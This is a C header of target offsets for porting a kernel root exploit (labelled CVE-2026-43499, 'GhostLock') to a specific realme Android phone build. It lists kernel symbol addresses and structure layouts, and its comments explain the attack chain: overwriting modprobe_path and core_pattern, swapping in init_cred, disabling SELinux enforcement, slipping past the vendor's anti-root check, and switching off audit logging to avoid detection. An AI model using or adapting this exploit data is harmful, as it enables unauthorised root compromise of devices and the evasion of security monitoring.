#ifndef TARGET_H
#define TARGET_H

/*
 * realme 5i RMX2030EX (Android 10, RMX2030EX_11_C.73, kernel 4.14.117-perf+)
 * Target offsets for CVE-2026-43499 (GhostLock) port.
 *
 * Symbols: exact vmlinux_c73 from boot.img (OFP C.73, SHA256 verified).
 * VA_BITS=39, PAGE_OFFSET=0xffffffc000000000 (verified in disasm/config).
 * KASLR: KGSL stale-VMA disclosure of ext4_file_vm_ops (no perf).
 * Structural offsets: disassembly of our exact vmlinux + matching source.
 */

#define BUILD_VARIANT_LABEL "rmx2030ex_11_c73"
#define BUILD_FINGERPRINT "realme/RMX2030EX/RMX2030:10/QKQ1.200209.002/1630563633000:user/release-keys"

/* 39-bit VA, 4K pages, 2MiB block mappings, KPTI (CONFIG_UNMAP_KERNEL_AT_EL0=y) */
#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL
#define P0_PAGE_OFFSET 0xffffffc000000000ULL
#define P0_PHYS_OFFSET 0x80000000ULL
#define P0_KERNEL_PHYS_LOAD 0x88080000ULL
#define KERNELSNITCH_IDENTITY_START 0xffffffc000000000ULL
/* 8GB DRAM direct-map window for kernelsnitch brute-force */
#define KERNELSNITCH_IDENTITY_END 0xffffffc040000000ULL
#define DIRECT_MAP_BASE 0xffffffc000000000ULL
#define DIRECT_MAP_END 0xffffffffffffffffULL
/* VA39 4.14: VMEMMAP_SIZE = 1<<(39-12-1+6) = 4GB; VMEMMAP_START = PAGE_OFFSET - 4GB */
#define VMEMMAP_START 0xffffffbf00000000ULL

/* pselect waiter word shift (legacy; sendmsg route does not use it) */
#define PSELECT_WAITER_WORD_SHIFT 16

/* --- Symbol offsets (relative to KIMAGE_TEXT_BASE, kallsyms of C.23) --- */

/* Root payload */
#define COMMIT_CREDS_OFF 0x000658d0ULL
#define PREPARE_KERNEL_CRED_OFF 0x00065c08ULL
#define OVERRIDE_CREDS_OFF 0x00065b58ULL
#define GET_TASK_CRED_OFF 0x000653d8ULL
#define INIT_TASK_OFF 0x01d9cb80ULL
#define INIT_UTS_NS_OFF 0x01d9c938ULL
#define INIT_CRED_OFF 0x01dae2f0ULL
#define INIT_USER_NS_OFF 0x01dacbb8ULL
#define INIT_GROUPS_OFF 0x01dae2e8ULL

/* KASLR / memory layout */
#define MEMSTART_ADDR_OFF 0x01783a08ULL
#define MODULE_ALLOC_BASE_OFF 0x017839f0ULL
#define RESERVED_MEM_OFF 0x02de7f88ULL
#define EMPTY_ZERO_PAGE_OFF 0x02001000ULL
#define ROOT_TASK_GROUP_OFF 0x02007e80ULL
#define KPTR_RESTRICT_OFF 0x01d9c690ULL
#define SYSCALL_BOOTID_OFF 0x029b44a8ULL
#define NFULNL_LOGGER_OFF 0x01d927f0ULL
#define LOGGERS_0_1_OFF 0x01d92700ULL

/* Ashmem (Android 11, misc-based; compat_ashmem_ioctl EXISTS as compat_ashmem_ioctl) */
#define ASHMEM_MISC_FOPS_OFF 0x01f6c720ULL
#define ASHMEM_FOPS_OFF 0x012d2b90ULL
#define ASHMEM_MISC_OFF 0x01f6c710ULL
/* modprobe_path[] (kernel .data): byte-level verified -- the 256-byte
 * buffer "/sbin/modprobe\0"+zero-padding sits at file offset 0x2122ea0
 * (.kernel2) = VA 0xffffff800a42edb8, and the kern_table sysctl entry at
 * VA 0xffffff800a42b168 (procname "modprobe", maxlen 256, mode 0644)
 * stores .data = 0xffffff800a42edb8 via .rela.dyn (r_offset 0xa42b170,
 * R_AARCH64_RELATIVE).  Session 26 write-only root chain: the configfs
 * READ primitive panics this kernel, the WRITE primitive works, so the
 * root chain is smt878u-style writeonly-modprobe. */
#define MODPROBE_PATH_OFF 0x01dae8c8ULL
#define MODPROBE_PATH (KIMAGE_TEXT_BASE + MODPROBE_PATH_OFF)
/* core_pattern[] (kernel .data, 128 bytes, default "core"): kern_table
 * entry @ 0xffffff800a42aee8 (procname "core_pattern", maxlen 128) stores
 * .data = 0xffffff800a45b7e8 via .rela.dyn.  Session 26 dual umh vector:
 * core_pattern pipe helpers go through call_usermodehelper directly --
 * no request_module / modules_disabled dependency. */
#define CORE_PATTERN_OFF 0x01ddaf30ULL
#define CORE_PATTERN (KIMAGE_TEXT_BASE + CORE_PATTERN_OFF)
#define ASHMEM_IOCTL_OFF 0x000c74a10ULL
#define ASHMEM_COMPAT_IOCTL_OFF 0x000c75210ULL
#define ASHMEM_MMAP_OFF 0x000c75260ULL
#define ASHMEM_OPEN_OFF 0x000c753c8ULL
#define ASHMEM_RELEASE_OFF 0x000c75440ULL
#define ASHMEM_READ_ITER_OFF 0x000c74958ULL
#define ASHMEM_LLSEEK_OFF 0x000c748b0ULL
#define ASHMEM_SHOW_FDINFO 0

/* file_operations / llseek / splice */
#define NOOP_LLSEEK_OFF 0x0001fa208ULL
#define GENERIC_FILE_LLSEEK_OFF 0x0001f9fd8ULL
#define GENERIC_FILE_SPLICE_READ_OFF 0x0023a588ULL
#define DEFAULT_FILE_SPLICE_READ_OFF 0x0023ca20ULL
#define KERNEL_WRITE_OFF 0x0001fab98ULL
#define FGET_OFF 0x000223a88ULL
#define FPUT_OFF 0x0001fee90ULL
#define SYS_IOCTL_OFF 0x000214370ULL

/* Configfs (4.14-gen with vmalloc'd bin_buffer) */
#define CONFIGFS_READ_FILE_OFF 0x0029b998ULL
#define CONFIGFS_WRITE_FILE_OFF 0x0029ba88ULL
#define CONFIGFS_READ_BIN_FILE_OFF 0x0029bc78ULL
#define CONFIGFS_WRITE_BIN_FILE_OFF 0x0029bdb0ULL
#define CONFIGFS_OPEN_BIN_FILE_OFF 0x0029bed0ULL
#define CONFIGFS_RELEASE_BIN_FILE_OFF 0x0029bee8ULL

/* Slab / memory allocator */
#define KMALLOC_CACHES_OFF 0x020350b0ULL
#define ANON_PIPE_BUF_OPS_OFF 0x011a0800ULL
#define ANON_PIPE_BUF_NOMERGE_OPS_OFF 0x011a0828ULL

/* SELinux / LSM */
#define SELINUX_STATE_OFF 0x02e17000ULL
#define SELINUX_ENFORCING_BOOT_OFF 0x02e17000ULL
#define SECURITY_HOOK_HEADS_OFF 0x01783f08ULL

/* CVE-2026-43499 trigger path (rtmutex PI / futex) */
#define RT_MUTEX_START_PROXY_LOCK_OFF 0x000b9698ULL
#define REMOVE_WAITER_OFF 0x000b9728ULL
#define RT_MUTEX_SLOWLOCK_OFF 0x01142010ULL
#define RT_MUTEX_SETPRIO_OFF 0x00074e38ULL
#define MARK_WAKEUP_NEXT_WAITER_OFF 0x000b8fe8ULL
#define FUTEX_REQUEUE_OFF 0x000f6a78ULL
#define FUTEX_LOCK_PI_OFF 0x000f7998ULL
#define FUTEX_WAKE_OFF 0x000f47d8ULL

/* Symbolics */
#define KALLSYMS_LOOKUP_NAME_OFF 0x00104738ULL

/* --- perf slide: deterministic syscall-entry probe (validated 20.12.2026) --- */
/* mode-IP of a getpid/getuid busy loop under PERF_COUNT_SW_CPU_CLOCK is
 * el0_svc_naked+8 in essentially every sample; _text_rt = ip - 0x3f94. */
#define PERF_SVC_ENTRY_OFF 0x3f94ULL
/* cross-check: sys_getpid (_text+0x58cb8) must appear among hot IPs */
#define PERF_GETPID_OFF 0x58cb8ULL
#define PERF_GETUID_OFF 0x58d48ULL

#define COMMIT_CREDS (KIMAGE_TEXT_BASE + COMMIT_CREDS_OFF)
#define PREPARE_KERNEL_CRED (KIMAGE_TEXT_BASE + PREPARE_KERNEL_CRED_OFF)
#define OVERRIDE_CREDS (KIMAGE_TEXT_BASE + OVERRIDE_CREDS_OFF)
#define GET_TASK_CRED (KIMAGE_TEXT_BASE + GET_TASK_CRED_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_UTS_NS (KIMAGE_TEXT_BASE + INIT_UTS_NS_OFF)
#define INIT_CRED (KIMAGE_TEXT_BASE + INIT_CRED_OFF)
#define INIT_USER_NS (KIMAGE_TEXT_BASE + INIT_USER_NS_OFF)
#define INIT_GROUPS (KIMAGE_TEXT_BASE + INIT_GROUPS_OFF)
#define MEMSTART_ADDR (KIMAGE_TEXT_BASE + MEMSTART_ADDR_OFF)
#define MODULE_ALLOC_BASE (KIMAGE_TEXT_BASE + MODULE_ALLOC_BASE_OFF)
#define RESERVED_MEM (KIMAGE_TEXT_BASE + RESERVED_MEM_OFF)
#define EMPTY_ZERO_PAGE (KIMAGE_TEXT_BASE + EMPTY_ZERO_PAGE_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define KPTR_RESTRICT (KIMAGE_TEXT_BASE + KPTR_RESTRICT_OFF)
#define SYSCALL_BOOTID (KIMAGE_TEXT_BASE + SYSCALL_BOOTID_OFF)
#define NFULNL_LOGGER (KIMAGE_TEXT_BASE + NFULNL_LOGGER_OFF)
#define LOGGERS_0_1 (KIMAGE_TEXT_BASE + LOGGERS_0_1_OFF)
#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_MISC (KIMAGE_TEXT_BASE + ASHMEM_MISC_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_READ_ITER (KIMAGE_TEXT_BASE + ASHMEM_READ_ITER_OFF)
#define ASHMEM_LLSEEK (KIMAGE_TEXT_BASE + ASHMEM_LLSEEK_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define GENERIC_FILE_LLSEEK (KIMAGE_TEXT_BASE + GENERIC_FILE_LLSEEK_OFF)
#define GENERIC_FILE_SPLICE_READ (KIMAGE_TEXT_BASE + GENERIC_FILE_SPLICE_READ_OFF)
#define DEFAULT_FILE_SPLICE_READ (KIMAGE_TEXT_BASE + DEFAULT_FILE_SPLICE_READ_OFF)
#define KERNEL_WRITE (KIMAGE_TEXT_BASE + KERNEL_WRITE_OFF)
#define FGET (KIMAGE_TEXT_BASE + FGET_OFF)
#define FPUT (KIMAGE_TEXT_BASE + FPUT_OFF)
#define SYS_IOCTL (KIMAGE_TEXT_BASE + SYS_IOCTL_OFF)
#define CONFIGFS_READ_FILE (KIMAGE_TEXT_BASE + CONFIGFS_READ_FILE_OFF)
#define CONFIGFS_WRITE_FILE (KIMAGE_TEXT_BASE + CONFIGFS_WRITE_FILE_OFF)
#define CONFIGFS_READ_BIN_FILE (KIMAGE_TEXT_BASE + CONFIGFS_READ_BIN_FILE_OFF)
#define CONFIGFS_WRITE_BIN_FILE (KIMAGE_TEXT_BASE + CONFIGFS_WRITE_BIN_FILE_OFF)
#define CONFIGFS_OPEN_BIN_FILE (KIMAGE_TEXT_BASE + CONFIGFS_OPEN_BIN_FILE_OFF)
#define CONFIGFS_RELEASE_BIN_FILE (KIMAGE_TEXT_BASE + CONFIGFS_RELEASE_BIN_FILE_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)
#define ANON_PIPE_BUF_NOMERGE_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_NOMERGE_OPS_OFF)
#define SELINUX_STATE (KIMAGE_TEXT_BASE + SELINUX_STATE_OFF)
#define SELINUX_ENFORCING_BOOT (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_BOOT_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define RT_MUTEX_START_PROXY_LOCK (KIMAGE_TEXT_BASE + RT_MUTEX_START_PROXY_LOCK_OFF)
#define REMOVE_WAITER (KIMAGE_TEXT_BASE + REMOVE_WAITER_OFF)
#define RT_MUTEX_SLOWLOCK (KIMAGE_TEXT_BASE + RT_MUTEX_SLOWLOCK_OFF)
#define RT_MUTEX_SETPRIO (KIMAGE_TEXT_BASE + RT_MUTEX_SETPRIO_OFF)
#define MARK_WAKEUP_NEXT_WAITER (KIMAGE_TEXT_BASE + MARK_WAKEUP_NEXT_WAITER_OFF)
#define FUTEX_REQUEUE (KIMAGE_TEXT_BASE + FUTEX_REQUEUE_OFF)
#define FUTEX_LOCK_PI (KIMAGE_TEXT_BASE + FUTEX_LOCK_PI_OFF)
#define FUTEX_WAKE (KIMAGE_TEXT_BASE + FUTEX_WAKE_OFF)
#define KALLSYMS_LOOKUP_NAME (KIMAGE_TEXT_BASE + KALLSYMS_LOOKUP_NAME_OFF)

/* --- SLIDE legacy defines (compile compat; boot_id route is replaced by perf) --- */
#define SLIDE_LOGGERS_0_1_OFF 0x01d92700ULL
#define SLIDE_NFULNL_LOGGER_OFF 0x01d927f0ULL
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x029b44a8ULL
#define SLIDE_SYSCTL_BOOTID_OFF 0x029b44a8ULL
#define SLIDE_INIT_TASK_OFF 0x01d9cb80ULL
#define SLIDE_ROOT_TASK_GROUP_OFF 0x02007e80ULL
#define SLIDE_WONLY_BOOTID 1
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)

/* --- 4.14 OPLUS selinux_state: bools are BYTES (selinux_init disasm s27:
 * memset(state,0,0x20); strb enforcing_boot,[state,#1]; strb checkreqprot,[state,#2]) --- */
/* SESSION 27 FIX: enforcing is BYTE at state+1, NOT +4 (the old +4 value
 * wrote policycap/padding -- root.c would have "disabled" SELinux into a
 * wrong slot; verified by enforcing_setup/selinux_init disasm). */
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_STATE_OFF)
#define SELINUX_ENFORCING_BYTE_OFF 0
#define SELINUX_CRED_BLOB_OFF 0
#define SELINUX_CRED_OSID_OFF 0
#define SELINUX_CRED_SID_OFF 4
#define SELINUX_KERNEL_SID 1

/* --- SESSION 28: OPLUS_ROOT_CHECK (is_unlocked flag -- DO NOT WRITE) ---
 * s28 weapon-1: the full initcred chain landed (kernel-confirmed
 * "oplus_root_check_succ ... curr_uid@@0"), then the vendor anti-root
 * KILLED the process: el0_svc wraps EVERY native syscall in
 * oplus_root_check (0xffffff80080a229c) which snapshots cred->
 * {uid,euid,fsuid}, runs the real syscall, and on a uid transition
 * calls oplus_root_check_succ -> kevent_send_to_user (init then
 * SIGKILLs the tree) + msleep(5000) + oplus_root_reboot ->
 * do_group_exit(SIGKILL).  Two bypasses exist: (a) is_unlocked()
 * (0xffffff80080a2288) reads *(u32*)0x1dc6af8 == 1 and skips -- but
 * s28 weapon-3 PROVED that word sits in __ro_after_init
 * [__start_ro_after_init=0xe4ea51, __end_ro_after_init=0xe53450]:
 * writing it PANICS (strict ro-after-init) -- NEVER write it; (b) the
 * wrapper only inspects the CALLER's OWN cred and takes an early-out
 * when the pre-syscall uid is already 0 -- the exploit's sacrifice
 * writer (fops.c) forks a child that writes the PARENT's task->cred
 * slots, so no syscall ever observes a uid transition.  The whitelist
 * (uid-changing syscalls 0x8f-0x93,0x95,0xcb,0xcc,0xd0,0xd2,0xd5,
 * 0xd6 = flock/msync/readv/writev/getsid/sysctl/setreuid/setregid/
 * setresuid/setresgid/setuid/setgid) documents which transitions the
 * vendor considers legitimate. */
#define OPLUS_UNLOCK_FLAG_OFF 0x01dceaf8ULL
#define OPLUS_UNLOCK_FLAG (KIMAGE_TEXT_BASE + OPLUS_UNLOCK_FLAG_OFF)

/* --- SESSION 28 (w5 lesson): audit-subsystem stall disarms.
 * Rooting with init_cred makes the process kernel_t; in permissive
 * mode every one of its syscalls emits AVC denials, and once the
 * audit backlog (limit 64) fills, audit_log_start() sleeps for
 * audit_backlog_wait_time (default 60s) INSIDE the stalled syscall --
 * w5's root process crawled and died mid-tail with the log frozen.
 * The sacrifice writer lifts the limit and disables the wait/rate
 * gates first (all plain RW .data ints; offsets re-verified by the
 * audit_log_start disasm: adrp 0xffffff800a43f000 + ldr #972 for
 * backlog_limit, kallsyms for the rest):
 *   audit_backlog_limit   0xffffff800a43f3cc (off 0x23bf3cc) -> 0x1000000
 *   audit_backlog_wait_time 0xffffff800a43f3e0 (off 0x23bf3e0) -> 0
 *   audit_rate_limit      0xffffff800a7f9540 (off 0x2779540) -> 0
 * (w6 lesson: the first attempt used offsets each 0x8000 short --
 * the writes landed harmlessly in unrelated .data and the audit
 * flood stayed; verify subtractions from KIMAGE_TEXT_BASE!) */
#define AUDIT_BACKLOG_LIMIT_OFF 0x01dbec7cULL
#define AUDIT_BACKLOG_WAIT_TIME_OFF 0x01dbec90ULL
#define AUDIT_RATE_LIMIT_OFF 0x02032358ULL
#define AUDIT_BACKLOG_LIMIT (KIMAGE_TEXT_BASE + AUDIT_BACKLOG_LIMIT_OFF)
#define AUDIT_BACKLOG_WAIT_TIME (KIMAGE_TEXT_BASE + AUDIT_BACKLOG_WAIT_TIME_OFF)
#define AUDIT_RATE_LIMIT (KIMAGE_TEXT_BASE + AUDIT_RATE_LIMIT_OFF)

/* --- skb payload layout (page-filler offsets, page-aligned) --- */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define FOPS_TABLE_OFF FOPS_OFF
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* --- rt_mutex_waiter: TRUE 4.14 layout (triple-verified on our binary) --- */
#define WAITER_TREE_ENTRY_OFF 0x00
#define WAITER_PI_TREE_ENTRY_OFF 0x18
#define WAITER_TASK_OFF 0x30
#define WAITER_LOCK_OFF 0x38
#define WAITER_PRIO_OFF 0x40
#define WAITER_DEADLINE_OFF 0x48
#define WAITER_SIZE 0x50

/* The sprayed fake waiter uses the SAME (true) layout — PCKM00's 6.x-style
 * FAKE_WAITER_* values were the root cause of its crashes. */
#define FAKE_WAITER_TREE_ENTRY_OFF WAITER_TREE_ENTRY_OFF
#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF WAITER_PI_TREE_ENTRY_OFF
#define FAKE_WAITER_PI_TREE_PRIO_OFF WAITER_PRIO_OFF
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF WAITER_DEADLINE_OFF
#define FAKE_WAITER_TASK_OFF WAITER_TASK_OFF
#define FAKE_WAITER_LOCK_OFF WAITER_LOCK_OFF
#define FAKE_WAITER_WAKE_STATE_OFF 0x50
#define FAKE_WAITER_WW_CTX_OFF 0x58

/* --- fake task_struct fields (our build, disasm ground truth) --- */
#define FAKE_TASK_USAGE_OFF 0x68
#define FAKE_TASK_ON_RQ_OFF 0x50
#define FAKE_TASK_PRIO_OFF 0xa8
#define FAKE_TASK_NORMAL_PRIO_OFF 0xb0
#define FAKE_TASK_TASK_GROUP_OFF 0x400
#define FAKE_TASK_PI_LOCK_OFF 0x8e4
#define FAKE_TASK_PI_WAITERS_OFF 0x8f0
#define FAKE_TASK_PI_TOP_TASK_OFF 0x900
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x908

#define CRED_SECUREBITS_OFF 36
#define CRED_CAPS_OFF 40

#define SECCOMP_MODE_OFF 0x00
#define SECCOMP_FILTER_COUNT_OFF 0x04
#define SECCOMP_FILTER_OFF 0x08
#define TIF_SECCOMP_BIT 11
#define PFA_NO_NEW_PRIVS_BIT 0

/* --- rt_mutex (upstream 4.14: 8-byte spinlock) --- */
#define RT_MUTEX_WAIT_LOCK_OFF 0x00
#define RT_MUTEX_WAITERS_OFF 0x08   /* rb_root_cached { rb_node@+8, rb_leftmost@+0x10 } */
#define RT_MUTEX_OWNER_OFF 0x18

/* --- task_struct (our OPPO/OPLUS 4.14.180 build; SIZE 0x1000) ---
 * Session 27 binary verification (vmlinux_C23.elf):
 *   real_parent@0x660  <- sys_getppid: ldr x0,[task,#1632]; rela: init_task+0x660=&init_task
 *   real_cred@0x7f8    <- exit_creds: ldr [task,#2040]; rela: init_task+0x7f8=&init_cred
 *   cred@0x800         <- exit_creds: ldr [task,#2048]; rela: init_task+0x800=&init_cred
 *   copy_process CLONE_THREAD (tst #0x18000): p->real_parent = current->real_parent
 *     => a marked pthread in a forked child leaks child->real_parent = OUR task.
 * init_cred (rela dump): usage=4, uid/gid=0, caps=0x3fffffffff, user=&root_user,
 *   user_ns=&init_user_ns, group_info=&init_groups, security=runtime kernel sid. */
#define TASK_PID_OFF 0x668
#define TASK_TGID_OFF 0x66c
#define TASK_REAL_PARENT_OFF 0x678
#define TASK_PARENT_OFF 0x680
#define TASK_TASKS_OFF 0x568
#define TASK_THREAD_GROUP_OFF 0x718
#define TASK_MM_OFF 0x5b8
#define TASK_ACTIVE_MM_OFF 0x5c0
#define TASK_REAL_CRED_OFF 0x810
#define TASK_CRED_OFF 0x818
#define TASK_COMM_OFF 0x820
#define TASK_FS_OFF 0x848
#define TASK_FILES_OFF 0x850
#define TASK_NSPROXY_OFF 0x858
#define TASK_SIGNAL_OFF 0x860
#define TASK_SIGHAND_OFF 0x868
#define TASK_PIDS_OFF 0x5f0
#define TASK_THREAD_OFF 0xd00
#define TASK_STACK_OFF 0x60
#define TASK_TI_FLAGS_OFF 0
#define TASK_TI_PREEMPT_OFF 8
#define TASK_TI_ADDR_LIMIT_OFF 0x10
#define TASK_PI_LOCK_OFF 0x8e4
#define TASK_PI_WAITERS_OFF 0x8f0
#define TASK_PI_TOP_TASK_OFF 0x900
#define TASK_PI_BLOCKED_ON_OFF 0x908
#define TASK_ATOMIC_FLAGS_OFF 0x630
#define TASK_PRIO_OFF 0xa8
#define TASK_STATIC_PRIO_OFF 0xac
#define TASK_NORMAL_PRIO_OFF 0xb0
#define TASK_RT_PRIORITY_OFF 0xb4
#define TASK_SCHED_CLASS_OFF 0xb8
#define TASK_SIZE 0x1000
#define TASK_THREAD_INFO_FLAGS_OFF 0
#define TASK_SECCOMP_OFF 0x8c8

/* --- thread_info (embedded at task_struct+0 on arm64 4.14) --- */
#define THREAD_INFO_FLAGS_OFF 0x00
#define THREAD_INFO_PREEMPT_OFF 0x08
#define THREAD_INFO_ADDR_LIMIT_OFF 0x10

/* --- cred (identical to upstream 4.14; init_cred rela-dump verified) --- */
#define CRED_USAGE_OFF 0
#define CRED_UID_OFF 4
#define CRED_GID_OFF 8
#define CRED_SUID_OFF 12
#define CRED_SGID_OFF 16
#define CRED_EUID_OFF 20
#define CRED_EGID_OFF 24
#define CRED_FSUID_OFF 28
#define CRED_FSGID_OFF 32
#define CRED_SECURITY_OFF 120
#define CRED_SIZE 168

/* --- pipe_buffer (upstream 4.14; pipe_write stride 0x28 verified) --- */
#define PIPE_BUFFER_PAGE_OFF 0x00
#define PIPE_BUFFER_OFFSET_OFF 0x08
#define PIPE_BUFFER_LEN_OFF 0x0c
#define PIPE_BUFFER_OPS_OFF 0x10
#define PIPE_BUFFER_FLAGS_OFF 0x18
#define PIPE_BUFFER_PRIVATE_OFF 0x20
#define PIPE_BUFFER_SIZE 0x28
#define PIPE_BUFFER_SLOTS 16
#define PIPE_BUF_FLAG_CAN_MERGE 0x10

/* --- pipe_inode_info (4.14 legacy nrbufs model; bufs@0x88 from alloc_pipe_info) --- */
#define PIPE_INODE_INFO_STRUCT_SIZE 0x88
#define PIPE_INODE_INFO_SIZE 0x90
#define PIPE_INODE_INFO_SLOTS_PER_PAGE 21
#define PIPE_NRB_UFS_OFF 0x38
#define PIPE_CURBUF_OFF 0x3c
#define PIPE_BUFFERS_OFF 0x40
#define PIPE_READERS_OFF 0x44
#define PIPE_WRITERS_OFF 0x48
#define PIPE_FILES_OFF 0x4c
#define PIPE_TMP_PAGE_OFF 0x60
#define PIPE_BUFS_OFF 0x88
#define PIPE_USER_OFF 0x80

/* --- struct file (4.14 arm64) --- */
#define FILE_F_PATH_OFF 16
#define FILE_F_OP_OFF 40
#define FILE_F_FLAGS_OFF 64
#define FILE_F_MODE_OFF 68
#define FILE_F_MAPPING_OFF 240

/* --- struct path / dentry / inode (4.14) --- */
#define PATH_MNT_OFF 0
#define PATH_DENTRY_OFF 8
#define DENTRY_D_FLAGS_OFF 0
#define DENTRY_D_NAME_OFF 32
#define DENTRY_D_INODE_OFF 48
#define INODE_I_MODE_OFF 0
#define INODE_I_UID_OFF 4
#define INODE_I_MAPPING_OFF 48
#define INODE_I_OP_OFF 32
#define INODE_I_FOP_OFF 368

/* --- files_struct / fdtable (init_files rela-dump verified) --- */
#define FD_TABLE_FDT_OFF 32
#define FD_TABLE_FDTAB_OFF 40
#define FDT_FD_OFF 8

/* --- nsproxy (4.14: pid_ns_for_children@0x20) --- */
#define NS_PROXY_UTS_OFF 8
#define NS_PROXY_IPC_OFF 16
#define NS_PROXY_MNT_OFF 24
#define NS_PROXY_PID_OFF 32
#define NS_PROXY_NET_OFF 40
#define COMMON_INUM_OFF 16

/* --- seq_file (4.14) --- */
#define SEQ_FILE_BUF_OFF 0
#define SEQ_FILE_SIZE_OFF 8
#define SEQ_FILE_FROM_OFF 16
#define SEQ_FILE_COUNT_OFF 24
#define SEQ_FILE_OP_OFF 96
#define SEQ_FILE_PRIVATE_OFF 120

/* --- configfs_buffer (OUR build: tail fields +8 vs PCKM00; disasm verified) --- */
#define CFG_COUNT_OFF 0x00
#define CFG_POS_OFF 0x08
#define CFG_PAGE_OFF 0x10
#define CFG_OPS_OFF 0x18
#define CFG_MUTEX_OFF 0x20
#define CFG_MUTEX_OWNER_OFF 0x20
#define CFG_MUTEX_WAIT_LOCK_OFF 0x28
#define CFG_MUTEX_OSQ_OFF 0x2c
#define CFG_MUTEX_WAIT_LIST_OFF 0x30
#define CFG_NEEDS_READ_FILL_OFF 0x48
#define CFG_READ_IN_PROGRESS_OFF 0x4c
#define CFG_WRITE_IN_PROGRESS_OFF 0x4d
#define CFG_BIN_BUFFER_OFF 0x50
#define CFG_BIN_BUFFER_SIZE_OFF 0x58
#define CFG_CB_MAX_SIZE_OFF 0x5c
#define CFG_ITEM_OFF 0x60
#define CFG_OWNER_OFF 0x68
#define CFG_BIN_ATTR_OFF 0x70

/* --- file_operations (upstream; ashmem_fops rela-dump verified) --- */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_ITERATE_OFF 0x30
#define FOPS_ITERATE_SHARED_OFF 0x38
#define FOPS_POLL_OFF 0x40
#define FOPS_UNLOCKED_IOCTL_OFF 0x48
#define FOPS_IOCTL_OFF FOPS_UNLOCKED_IOCTL_OFF
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x60
#define FOPS_FLUSH_OFF 0x68
#define FOPS_RELEASE_OFF 0x70
#define FOPS_FSYNC_OFF 0x78
#define FOPS_SPLICE_WRITE_OFF 0xb0
#define FOPS_SPLICE_READ_OFF 0xb8
#define FOPS_SHOW_FDINFO_OFF 0xd0

/* --- mm_struct / vm_area_struct (our mm_struct size = 0x3b0) --- */
#define MM_CONTEXT_ID_OFF 0x2d0
#define MM_OWNER_OFF 0x308
#define VMA_VM_MM_OFF 0x40
#define VMA_VM_FLAGS_OFF 0x50

/* --- misc */
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_PAGE_TYPE_OFF 0x30
#define STRUCT_SLAB_CACHE_OFF 0x08

/* --- sendmsg stack paint geometry (RMX2030 C.73 vmlinux disasm) ---
 * rt_waiter (inlined futex_wait_requeue_pi, do_futex frame): E-0x190
 * ___sys_sendmsg sockaddr `address`: E-0x178 = rt_waiter+0x18
 * iovstack: E-0x1f8 = waiter-0x68; 8 zero iovs (0x80 bytes) zero
 * waiter-0x68..waiter+0x17 (tree_entry+0x00..0x17).
 * paint (msg_name) starts at waiter+0x18 (pi_tree_entry), namelen 0x38:
 *   pi_tree.rb_parent_color 0x00, pi_tree.rb_right 0x08, rb_left 0x10,
 *   waiter->task 0x18, waiter->lock 0x20, waiter->prio 0x28,
 *   waiter->deadline 0x30. */
#define PAINT_NAMLEN 0x38
#define PAINT_TASK_OFF 0x18
#define PAINT_LOCK_OFF 0x20
#define PAINT_PRIO_OFF 0x28
#define PAINT_DEADLINE_OFF 0x30

#define TASK_THREAD_INFO_PREEMPT_OFF 0x8
#define TASK_THREAD_INFO_ADDR_LIMIT_OFF 0x10

/* --- Our SG-1200/KGSL and rawmidi write primitive --- */
